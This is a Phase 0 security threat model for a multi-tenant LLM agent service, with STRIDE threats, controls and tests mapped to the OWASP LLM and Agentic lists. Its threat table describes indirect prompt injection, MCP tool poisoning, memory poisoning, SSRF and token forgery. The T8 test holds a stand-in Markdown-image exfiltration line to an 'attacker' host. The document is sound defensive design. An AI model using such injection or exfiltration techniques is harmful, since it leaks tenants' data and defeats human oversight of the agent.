# Threat model

Status: Phase 0 draft, 2026-12-19. Method: STRIDE over the trust boundaries below, mapped to the OWASP LLM Top 10 (2026 edition) and the OWASP Top 10 for Agentic Applications (2026). Evidence and sources: `docs/research/findings/04-security-reliability.md`.

Wording rule for this project: we say "mapped to" these lists and "informed by" the NIST AI RMF. We never say "compliant" or "injection-proof". Published research shows detectors fail against adaptive attackers, so no control here depends on detecting an attack.

## 1. Scope

One agent service (FastAPI, LangGraph) serving several tenants: chat with customers, knowledge search in RAGFlow, seven first-party tools, an MCP client, model calls through a gateway, human approval, an admin console.

Out of scope: the security of the platform's Keycloak, BFF, Traefik and Postgres servers themselves (owned elsewhere); the model provider's handling of data (a contractual question, open).

## 2. Assets

| Id | Asset |
|---|---|
| A1 | Tenant customer and ticket data |
| A2 | Tenant documents and their index in RAGFlow |
| A3 | Conversation content, checkpoints and memory |
| A4 | Credentials: database, model-provider keys, gateway master key, RAGFlow key, MCP credentials, Langfuse keys |
| A5 | Audit log |
| A6 | The ability to change state: create a ticket, escalate, write memory |
| A7 | Model spend and service availability |
| A8 | Approval decisions |
| A9 | Agent policy: AgentSpec, prompts, tool registry, price table |

## 3. Trust boundaries

```mermaid
flowchart LR
  subgraph Browser
    UI[Console]
  end
  subgraph Platform edge
    BFF[BFF / session] --> GW[Traefik]
  end
  subgraph Agent service
    API[API + auth] --> RSL[Safety layer]
    RSL --> G[Graph]
    G --> T[Tool executor]
  end
  UI -- B1 --> BFF
  GW -- B1 --> API
  API -- B2 --> PG[(PostgreSQL, RLS)]
  G -- B3 --> LLM[Model gateway] --> P[Providers]
  U[Untrusted content:<br/>user text, documents,<br/>tool and MCP output] -. B4 .-> G
  T -- B5 --> RF[RAGFlow]
  T -- B6 --> MCP[MCP servers]
  REV[Reviewer] -- B7 --> API
  API -- B8 --> LF[Langfuse]
  HOST[Host and secret files] -. B9 .-> API
```

| Boundary | What crosses it | Who is trusted |
|---|---|---|
| B1 | Requests with a bearer token | Only a token that verifies; nothing in the body |
| B2 | SQL as the agent's own login `agent_app` with `app.tenant_id` | The database enforces tenancy; the service is not the last line |
| B3 | Prompts with customer data leave the server | The gateway holds provider keys; the service holds only a gateway key |
| B4 | Text enters the model context | Nothing. All of it is data |
| B5 | Queries and document content | Our adapter decides the dataset; RAGFlow's own tenancy is not relied on |
| B6 | Tool calls and results | Only allowlisted servers and pinned tool definitions |
| B7 | Approve or reject | A reviewer with the role, in the same tenant |
| B8 | Traces | Redacted before export |
| B9 | Secrets on disk | Root on the host |

## 4. Principles the controls follow

1. **Authority is in code.** Tenant, user and roles come from the verified token. The model can request a tool; the executor decides. A model's judgement that something is safe counts for nothing.
2. **Rule of Two.** The agent reads untrusted content, sees private data and can change state. With all three present, a change to a business record or to what the agent will later be told needs a human: `ticket.create` and `memory.write` pause for approval. Two writes do not: `handoff.escalate`, whose effect is to bring in a human, and the episode summary of a user's own conversation, which is visible to and deletable by that user. Approval mode is a property of the tool (`none`, `user_confirm`, `staff_approval`); an AgentSpec may raise it, never lower it.
3. **Side effects happen once.** A LangGraph node runs again from its start on resume. Side effects live in a node after the interrupt and carry an idempotency key backed by a unique constraint.
4. **Untrusted text is fenced.** Retrieved passages, tool results and MCP descriptions are wrapped in labelled delimiters, never placed in the system prompt, and never change policy.
5. **Nothing leaves by an unexpected door.** No tool takes an arbitrary URL. Rendered output has images removed and links restricted.
6. **Fail closed.** If authorisation, budget storage or policy cannot be evaluated, the action does not run.

## 5. Threats

| # | STRIDE | Threat | Control | Test |
|---|---|---|---|---|
| T1 | S | Forged, expired or wrong-audience token accepted | Fixed algorithm list, issuer, audience, expiry checked; keys by `kid` from the realm | Tokens with `alg=none`, HS256 signed with the public key, wrong audience, wrong issuer, expired: all 401 |
| T2 | E | Tenant or role taken on trust from body, header, tool argument or model output | `X-Tenant-ID` is only a request: the database checks active membership (`agent.enter_tenant`) and answers the permissions; the service has no right on platform tables; tool arguments carrying tenant fields are rejected by schema | A member of A naming B gets 403 and writes nothing; a tenant id in a body is ignored; revoked member, unknown person and unknown tenant all get the same 403 |
| T3 | I | Row-level security bypassed: owner or superuser connection, a table without `FORCE`, a background job without a tenant | Connect as the agent's own least-privilege role; jobs take their tenant from the work index and use the same tenant transaction; catalog check in CI | Query the catalog: every table forced except the listed exceptions; role owns nothing and has no `BYPASSRLS`; a job run with no tenant sees no rows |
| T4 | I | Tenant setting leaks across pooled connections | `set_config('app.tenant_id', $1, true)` inside a transaction, one code path | Two tenants interleaved on a pool of one; a query without the setting sees no rows |
| T5 | I | Another tenant's conversation reached by guessing or replaying an id | Server-minted ids resolved through an RLS-protected table before the checkpointer is touched | Tenant B asks for tenant A's id: 404 |
| T6 | T, E | A tampered checkpoint row executes code when loaded (CVE-2025-64439, CVE-2026-48775) | Pinned patched versions; strict deserialisation; checkpoint schema granted only to the agent's own login, not the login other platform services share; dependency audit | `pip-audit` in CI; grant check: `platform_app` cannot read or write the schema |
| T7 | T, E | Indirect injection in a document, ticket or tool result makes the agent change state | Approval bound to the exact action; reviewer sees a payload rendered by code; fenced content | Corpus of poisoned documents: no write without an approval row; payload shown equals payload executed |
| T8 | I | Injection exfiltrates data through a Markdown image or link | Images stripped, links allowlisted server-side; sanitiser and CSP in the console | Output containing `![](http://attacker/?q=...)` is neutralised; browser test for CSP |
| T9 | I | Injection drives read tools to return other customers' data within the tenant | Tools authorise per call on the caller's identity; field allowlists; result caps | Per-role tests; prompts asking to list customers |
| T10 | T | Approve action X, execute Y; or reuse an approval; or edit past the policy | Hash of tool, arguments, tenant, conversation, run and tool-call id; single-use consume in the same transaction as the write; expiry; edited arguments pass through policy again | Altered arguments rejected; double resume gives one ticket; expired rejected |
| T11 | E, S | Reviewer from the wrong tenant, without the role, or approving their own request where staff approval is required; someone other than the owner confirming a user confirmation | Authorised by approval mode at decision time, with the decider's own token | Wrong tenant, wrong role, self-approval |
| T12 | T | Duplicate side effects from retries, double clicks, replay, model fallback or two executors on one run | Tool executions keyed by run and tool-call id with the stored result returned on replay; side effect after the interrupt; run epoch refuses a stale executor's writes; decisions are compare-and-set | Kill the process between write and checkpoint, resume: one ticket. Repeat a POST with the same key. Force two executors: one is refused. Double approve: one resume |
| T13 | T, E | MCP tool poisoning, description changed after approval, one server shadowing another's tool | Static server allowlist; tool definitions pinned by hash, a change disables the tool; names prefixed by server; read-only in v1 | Fixture server changes a description: tool disabled and an alert raised |
| T14 | S, E | User token forwarded to an MCP server or RAGFlow | A credential issued for that server; outbound headers built by the adapter | Captured outbound requests carry no user token |
| T15 | I | Request forgery through MCP discovery or any URL-taking path | Host allowlist, HTTPS outside local, private ranges blocked, no redirects | `169.254.169.254`, `localhost`, redirect chains refused |
| T16 | I | Cross-tenant retrieval: wrong dataset or missing filter | Dataset ids resolved from the tenant server-side; every returned chunk checked against them | Two tenants seeded with canary strings; no cross hit |
| T17 | D | Spend or availability exhausted: loops, floods, very large inputs | Budget reservation before each model call; limits on steps, tool calls, time; rate limits; input size limit; concurrency cap | Loop fixture stops at the cap; an exhausted tenant does not affect another |
| T18 | D | A model, RAGFlow, MCP or Langfuse outage cascades; streams hang on deploy | Timeouts, circuit breakers, degraded answers, graceful stream shutdown; tracing never blocks a run | Each dependency blackholed in turn; SIGTERM during a stream |
| T19 | R, T | Actions cannot be attributed, or the audit log is altered | Insert-only grant; hashed and redacted arguments; correlation ids. A hash chain with off-host export is not in v1 and is listed as residual risk | `UPDATE` and `DELETE` on audit denied |
| T20 | I | Secrets or personal data leak through environment, logs, traces, prompts or backups | Secrets as files; redaction before logs and traces; no secrets in prompts; retention jobs. Backups and their encryption are the platform's | Secret scan in CI; seeded personal data and tokens absent from captured logs and traces |
| T21 | E, T | A component calls a provider directly and escapes metering | Provider keys exist only in the gateway; the service image has none; import rule forbids provider SDKs outside the model module | Architecture test on imports; service starts with no provider key |
| T22 | T | User content rewrites agent policy through memory or feedback | Memory writes are typed, approved and stored as facts with provenance; procedural memory changes only through a reviewed release | Conversation that tries to save an instruction as a fact: stored as data or refused, never loaded as policy |
| T23 | T | Price table or AgentSpec changed without review | Versioned files in the repository, loaded read-only; version recorded on every run | Run records carry spec, prompt and price versions |
| T24 | E | Admin endpoint reachable by a normal user | Role check in a backend dependency on every admin route | Every admin route called with a user token: 403 |

## 6. Mapping

| OWASP LLM 2026 | Threats |
|---|---|
| LLM01 Prompt Injection | T7, T8, T9, T22 |
| LLM02 Sensitive Information Disclosure | T3, T4, T5, T9, T16, T20 |
| LLM03 Excessive Agency | T7, T10, T12, T13 |
| LLM04 Supply Chain | T6, T13, T21 |
| LLM05 Data and Model Poisoning | T7, T22 |
| LLM06 Unbounded Consumption | T17, T21 |
| LLM07 Misinformation | Citations required when knowledge is used; evaluation of groundedness |
| LLM08 Hidden Context Exposure | No secrets or authorisation rules in prompts; T20 |
| LLM09 Vector and Embedding Weaknesses | T16 |
| LLM10 Improper Output Handling | T8; tool arguments validated by schema |

| OWASP Agentic 2026 | Threats |
|---|---|
| ASI01 Goal Hijack | T7, T22 |
| ASI02 Tool Misuse | T9, T10, T12 |
| ASI03 Identity and Privilege Abuse | T2, T11, T14 |
| ASI04 Agentic Supply Chain | T13 |
| ASI05 Unexpected Code Execution | T6; no code-execution tool exists |
| ASI06 Memory and Context Poisoning | T22 |
| ASI07 Insecure Inter-Agent Communication | Not applicable: one agent |
| ASI08 Cascading Failures | T18 |
| ASI09 Human-Agent Trust Exploitation | T10: the approval screen is rendered by code |
| ASI10 Rogue Agents | T17; per-tenant switch (`tenant_release.enabled`, ADR-0018) |

## 7. Accepted residual risk in v1

- Injection that changes the wording of an answer to a user in the same tenant. Reduced by citations and evaluation, not prevented.
- A reviewer approving an action without reading it.
- Customer data is sent to the model provider.
- Compromise of the single host exposes everything on it.
- Circuit-breaker state is per process.
- A database administrator can alter audit rows; there is no hash chain in v1.
- Between a lost lease and the next heartbeat, a stale executor can still write checkpoints (not tool effects, budget or messages).
- Text is streamed before whole-answer checks finish; a failed check retracts it after the user may have read it.

## 8. Open items

| Item | Needed before |
|---|---|
| Whether row-level security can be applied to the checkpoint tables without breaking the checkpointer | Phase 2 |
| Keycloak audience and tenant claim on the tokens the BFF forwards | Phase 1 |
| Patched version for CVE-2026-48775 | Phase 1 dependency pin |
| Licence of any injection detector used as a logged signal | Phase 4, only if adopted |
| Data-processing terms with the chosen model provider | Before real customer data |
